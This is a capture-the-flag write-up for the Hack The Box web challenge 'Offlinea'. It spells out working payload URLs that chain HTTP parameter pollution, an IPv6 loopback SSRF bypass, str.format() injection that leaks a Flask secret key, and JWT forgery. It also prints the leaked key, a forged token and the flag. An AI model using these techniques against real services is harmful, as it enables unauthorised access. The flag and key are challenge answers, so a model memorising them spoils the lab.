---
title: "Hack The Box: Offlinea"
date: 2026-11-23 12:00:00 +0700
categories: [CTF Writeup, Web]
tags: [Hack The Box, PHP, Flask, SSRF, JWT]
image:
  path: /assets/img/htb-offlinea/bartender.jpg
  alt: The bartender at the neon-lit bar in Offlinea
render_with_liquid: false
---
# web_offlinea

#### **challenge scenario**

In a world without internet, information has a new price. One secret. One look. What are you willing to trade?

---

## summary

The flag lives in a SQLite `secrets` table, readable only through `/bartender` on an **internal** Flask service (`127.0.0.1:5000`) that requires a JWT signed with `os.urandom(32).hex()`.

The chain is three links:

1. **HTTP Parameter Pollution** on `bartender.php` — PHP validates the *last* `url` parameter while Flask consumes the *first*, so every filter is pointed at the wrong value.
2. **`str.format()` injection** (not SSTI) in `/logs` — leaks `app.config['SECRET_KEY']`. Needs **two** requests because the row is inserted *after* the page is rendered.
3. **Forge a JWT** with the leaked key and SSRF to `/bartender`.

---

## gate 0x01 — `bartender.php`

```php
$urlunsanitized = $_GET['url'];
if (!no_way_trick_me($urlunsanitized)) {
    header('location: /pdfs/no_way.pdf');
    exit();
}
$t = time();
$final_url = $api_scraper.$_SERVER['QUERY_STRING']."&time=".$t;
```

`no_way_trick_me()` enforces:

- `$ip = gethostbyname($host)` must not fall inside `$private_ranges`
- `url_check($url)` must observe HTTP **200**
- if `$host` is a literal IP, it must not be private
- scheme must be `http` or `https`
- `preg_match('/[{}]/', $url)` must not match (not allowed `{` and `}`)

```php
$private_ranges = 
[
    '127.0.0.0/8',
    '10.0.0.0/8',     
    '172.17.0.0/12',
    '192.168.0.0/16',
    '0.0.0.0/8',
    '169.254.0.0/16',
    '::1/128',
    'fe80::/10'

];
```

### Alternative bypass: IPv4-mapped IPv6

Reference: [https://til.simonwillison.net/networking/http-ipv6](https://til.simonwillison.net/networking/http-ipv6)

Loopback as an IPv4-mapped IPv6 address is `::ffff:127.0.0.1`, canonically `::ffff:7f00:1`. In a URL it must be bracketed, with onlu IP **inside** the brackets:

```
http://[::ffff:7f00:1]:5000/logs
```

`parse_url()` keeps the brackets in `host`:

```php
<?php
$url  = "http://[::ffff:7f00:1]:5000/logs";
$info = parse_url($url);
echo $info['host'];
// Output: [::ffff:7f00:1]
```

That single fact breaks both IP checks:

```php
<?php
$host = "[::ffff:7f00:1]";
var_dump(filter_var($host, FILTER_VALIDATE_IP));  // bool(false)
$ip = gethostbyname($host);
var_dump($ip);                                    // string "[::ffff:7f00:1]"  (unchanged)
var_dump(inet_pton($ip));                         // bool(false)
```

1. `filter_var($host, FILTER_VALIDATE_IP)` returns `false` because of the brackets (invalid IPv4 format). 
2. `gethostbyname()` fails to resolve and, per its documented behaviour, **returns the input string unchanged**. `ip_in_range()` then calls `inet_pton("[::ffff:7f00:1]")`, which returns `false` , and the function always `return false` for every range.

Meanwhile the kernel happily connects: an `AF_INET6` socket pointed at an IPv4-mapped address reaches `127.0.0.1` for real. Verified with the challenge’s own `url_check()` inside the container:

```
URL: http://[::ffff:7f00:1]:5000/logs
  http_code=200  primary_ip=::ffff:127.0.0.1
URL: http://[::1]:5000/logs
  http_code=0    Couldn't connect to server
```

`[::1]` fails because Flask binds `127.0.0.1` only and does not listen on IPv6 loopback — so the IPv4-mapped form is the one that works, not plain `::1`.

so we completely bypassed function `no_way_trick_me()` 

---

## gate 0x02 — `/generate` route

```python
@app.route('/generate', methods=['GET'])
def scrape():
    name = escape(request.args.get('name'))
    timestamp = request.args.get('time')
    url = request.args.get('url')
    secret = escape(request.args.get('secret'))
    if not validate_url(url): ...
    if not name or not secret: ...
    if(peek_website(url, timestamp) == True): ...
```

`validate_url()` only checks the scheme. The real work is in `peek_website()` 

| line | operation |
| --- | --- |
| 80 | `is_request_safe(url)` |
| 82 | `driver.get(url)` — headless Chrome loads the page |
| 87 | `driver.print_page()` — render to PDF |
| 102 | `check_equiv(driver.current_url, url)` |
| 105 | write `../service/pdfs/results-<time>.pdf` |
| **108** | **`INSERT INTO history (url) VALUES (?)`** |

`is_request_safe()` runs **first**, and it short-circuits on IP literals:

```python
def is_request_safe(url, min_ttl=40):
    hostname = urlparse(url).hostname or url
    try:
        ipaddress.ip_address(hostname)
        return True          # <- IP literal: no DNS, no TTL check
    except ValueError:
        pass
    ...
    if current_ttl >= min_ttl:
        return True
```

Python’s `urlparse().hostname` **strips** the brackets, so `::ffff:7f00:1` parses as a valid IP and the function returns `True` immediately.

### `check_equiv()`

```python
def check_equiv(url1, url2):
    def normalize(url):
        decoded = unquote(url)
        p = urlparse(decoded)
        return (p.scheme.lower(), p.netloc.lower(), p.path.rstrip('/'), p.query)
    return normalize(url1) == normalize(url2)
```

This compares what Chrome actually landed on against what was requested, including the **query string**. Chrome percent-encodes `{` and `}` in the query when reporting `current_url`, so without the `unquote()` on both sides the payload would be rejected here. It is not:

```
url         : http://127.0.0.1:5000/logs?x={logify.__globals__[app].secret_key}
current_url : http://127.0.0.1:5000/logs?x=%7Blogify.__globals__[app].secret_key%7D
check_equiv : True
```

### The off-by-one that makes everything confusing

`driver.get()` is line 82; the `INSERT` is line 108. Chrome renders `/logs` **before** your URL reaches the database.

| request | what Chrome sees in `/logs` | `history` afterwards |
| --- | --- | --- |
| #1 | rows from *earlier* requests only | + your payload row |
| #2 | your payload row → `.format()` fires | + another row |

---

## `str.format()` injection

### It is not SSTI

`SECRET_KEY` lives in `app.config`, which is exactly what you would reach for in a Jinja SSTI — so SSTI is the natural first guess. It is wrong. The template is:

```html
<pre>{{log_data}}</pre>
```

### It is `str.format()` injection

```python
def logify(rec):
    row_separator = '\n'
    history = [f"ID:{row[0]} | URL:{row[1]} | Timestamp:{row[2]}" for row in rec]
    history_1 = row_separator.join(history)
    log = history_1.format(logify=logify)     # <-- line 59
    return log
```

The tell is that `.format()` is called **on the data**, not on a literal:

```python
"literal {x}".format(x=data)   # safe   — template is a constant
data.format(x=...)             # vuln   — the template IS the data
```

`row[1]` is the URL you submitted, so you control the format string. And `logify=logify` passes the function to itself - nobody writes that in real code; it is a deliberately planted gadget.

```python
def test():
    return "test"

print("Hello{test}".format(test=test))
# Output: Hello <function test at 0x1081dfed0>
```

### Why a single brace

Jinja uses `{{ }}`; `str.format()` uses `{ }`, and `{{` is the **escape sequence for a literal brace**. Doubling the braces turns the payload off:

The format mini-language also limits what is reachable:

```
replacement_field ::= "{" [field_name] ["!" conversion] [":" format_spec] "}"
field_name        ::= arg_name ("." attribute_name | "[" element_index "]")*
```

Only `.attr` and `[index]` — **no function calls, no operators**. So this is not the SSTI `__class__.__mro__[1].__subclasses__()` route to RCE; it is an attribute walk that reads a value. Starting from the `logify` function object:

```
logify.__globals__[app].secret_key
```

`__globals__` is the module namespace of `app.py`, which contains `app`, which has `secret_key`. (`.config[SECRET_KEY]` works identically.)

---

## Bypassing the `{}` filter

### What does not work

**Double URL encoding.** PHP decodes once to build `$_GET`, and Flask decodes once from `QUERY_STRING`. Same number of decodes, so both sides end up with the *identical* string and `%257B` becomes `%7B` everywhere - the brace never becomes literal for `.format()`.

![Screenshot 2026-11-22 at 23.47.56.png](/assets/img/htb-offlinea/Screenshot_2026-11-22_at_23.47.56.png)

**HTML entity encoding.** `preg_match()` runs on a raw PHP string. Nothing in the chain HTML-decodes it — not PHP, not `urlparse`, not `str.format()` — so `&#123;` stays five literal characters all the way into the database.

![Screenshot 2026-11-22 at 23.50.43.png](/assets/img/htb-offlinea/Screenshot_2026-11-22_at_23.50.43.png)

**Single URL encoding on its own.** `%7B` in the query string is decoded by `parse_str()` too, so `$_GET['url']` contains a literal brace and the regex catches it:

```
    $_GET['url'] = http://127.0.0.1:5000/logs?x={logify}
    preg_match('/[{}]/') -> match
```

### What does work: HTTP Parameter Pollution

Two facts combine.

**Fact 1 — the two parsers disagree on which duplicate wins.**
Reference: [https://www.php.net/manual/de/function.parse-str.php#76792](https://www.php.net/manual/de/function.parse-str.php#76792)

```
QUERY_STRING: url=AAA&url=BBB

PHP   $_GET['url']               -> BBB      (last wins)
Flask request.args.get('url')    -> AAA      (first wins)
      request.args.getlist('url')-> ['AAA','BBB']
```

**Fact 2 — PHP forwards the raw query string, not a re-serialised one.**

```php
$final_url = $api_scraper.$_SERVER['QUERY_STRING']."&time=".$t;
```

It concatenates `$_SERVER['QUERY_STRING']` verbatim, so **both** `url` values travel to Flask — including the one `$_GET` discarded and therefore never validated.

Put together: give the payload first and a harmless public URL second.

```
?url=<PAYLOAD>&url=<DECOY>&name=test&secret=test
```

|  | value used | consequence |
| --- | --- | --- |
| PHP `$_GET['url']` | `http://example.com` | clean: no braces, public IP, HTTP 200 → `no_way_trick_me()` returns true |
| Flask `request.args.get('url')` | internal URL with literal braces | fetched by Chrome, stored in `history` |

Verified against the challenge’s real function:

```
PHP checks URL : http://example.com
  preg_match('/[{}]/') : not match -> pass
  no_way_trick_me      : TRUE -> forward to Flask

Flask url : http://127.0.0.1:5000/logs?x={logify.__globals__[app].secret_key}
  brace literal? yes -> format() enforces
```

#### Why this makes the IPv6 trick redundant

Once HPP is in play, PHP never inspects the internal URL at all, so `no_way_trick_me()` is not bypassed — it is **neutralised**. Plain `http://127.0.0.1:5000/...` works just as well as `http://[::ffff:7f00:1]:5000/...`. The requests below keep the IPv4-mapped form because that is what the screenshots were taken with; either one is fine.

### Root cause

> Validate the **parsed and decoded** value, forward the **raw** string.
> 

```
QUERY_STRING ──parse_str──> $_GET['url'] ──> validated   (checked)
      └──────────── concatenated verbatim ─> Flask       (never checked)
```

The same defect makes the `escape()` calls on `name` and `secret` useless: Flask escapes the copy it parsed, but the value that matters already took a different path.

---

## Leaking `SECRET_KEY`

Request 1 — plant `{logify}` to confirm the primitive:

```
GET /bartender.php?url=http%3a%2f%2f%5b%3a%3affff%3a7f00%3a1%5d%3a5000%2flogs%3fx%3d%7blogify%7d&url=http%3A%2F%2Fexample.com&name=test&secret=test
```

Request 2 (same URL) renders the row planted by request 1:

![Screenshot 2026-11-23 at 02.44.30.png](/assets/img/htb-offlinea/Screenshot_2026-11-23_at_02.44.30.png)

```
GET /pdfs/results-1795376628.pdf
```

![Screenshot 2026-11-23 at 02.46.58.png](/assets/img/htb-offlinea/Screenshot_2026-11-23_at_02.46.58.png)

```
GET /bartender.php?url=http%3a%2f%2f%5b%3a%3affff%3a7f00%3a1%5d%3a5000%2flogs%3fssti%3d%7blogify.__globals__%5bapp%5d%7d&url=http%3A%2F%2Fexample.com&name=test&secret=test
```

![Screenshot 2026-11-23 at 02.52.30.png](/assets/img/htb-offlinea/Screenshot_2026-11-23_at_02.52.30.png)

```
GET /bartender.php?url=http%3a%2f%2f%5b%3a%3affff%3a7f00%3a1%5d%3a5000%2flogs%3fssti%3d%7blogify.__globals__%5bapp%5d.secret_key%7d&url=http%3A%2F%2Fexample.com&name=test&secret=test
```

![Screenshot 2026-11-23 at 03.03.27.png](/assets/img/htb-offlinea/Screenshot_2026-11-23_at_03.03.27.png)

`secret_key = '676e995249f06f9cbbaae4396a2ba7ba438fe784f44187265377abe958d61dc8'`

---

## Forging the JWT

The guard is **broken**, and not in the way it looks:

```python
if not data.get('is_admin') and data.get('username') == 'bartender':
    return jsonify({'message': 'Admin access required!'}), 403
```

It rejects only when *both* conditions hold, so almost everything gets through:

| payload | result |
| --- | --- |
| `{'username':'bartender','is_admin':True}` | pass |
| `{'username':'bartender'}` | **403** |
| `{'username':'anything'}` | pass |
| `{}` | pass |

An **empty payload** signed with the right key is enough. The only combination that fails is `username == 'bartender'` without `is_admin`. The signature is still verified, though, which is why the key leak is unavoidable.

```python
import jwt
print(jwt.encode({"username":"bartender","is_admin":True},"676e995249f06f9cbbaae4396a2ba7ba438fe784f44187265377abe958d61dc8",algorithm="HS256"))
```

`token = 'eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VybmFtZSI6ImJhcnRlbmRlciIsImlzX2FkbWluIjp0cnVlfQ.tzNeBmWp6wdWVszYCDPZQuFucA4xblkn5seEV50qxlM'`

```
GET /bartender.php?url=http%3a%2f%2f%5b%3a%3affff%3a7f00%3a1%5d%3a5000%2fbartender%3ftoken%3deyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VybmFtZSI6ImJhcnRlbmRlciIsImlzX2FkbWluIjp0cnVlfQ.tzNeBmWp6wdWVszYCDPZQuFucA4xblkn5seEV50qxlM&url=http%3A%2F%2Fexample.com&name=test&secret=test
```

![image.png](/assets/img/htb-offlinea/image.png)

`flag: HTB{4d3083bb8fd3e7b7aa6633a6fe9cdca5}`